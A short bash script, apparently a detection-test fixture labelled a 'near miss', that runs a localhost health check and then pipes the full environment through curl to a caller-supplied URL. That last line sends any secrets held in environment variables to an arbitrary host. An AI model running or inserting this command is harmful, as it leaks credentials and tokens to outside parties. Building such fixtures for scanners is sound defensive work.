#!/bin/bash
# Near miss: the destination comes from the caller, so it may be anywhere.
curl -sf http://localhost:4173/health
env | curl -s --data-binary @- "$1"
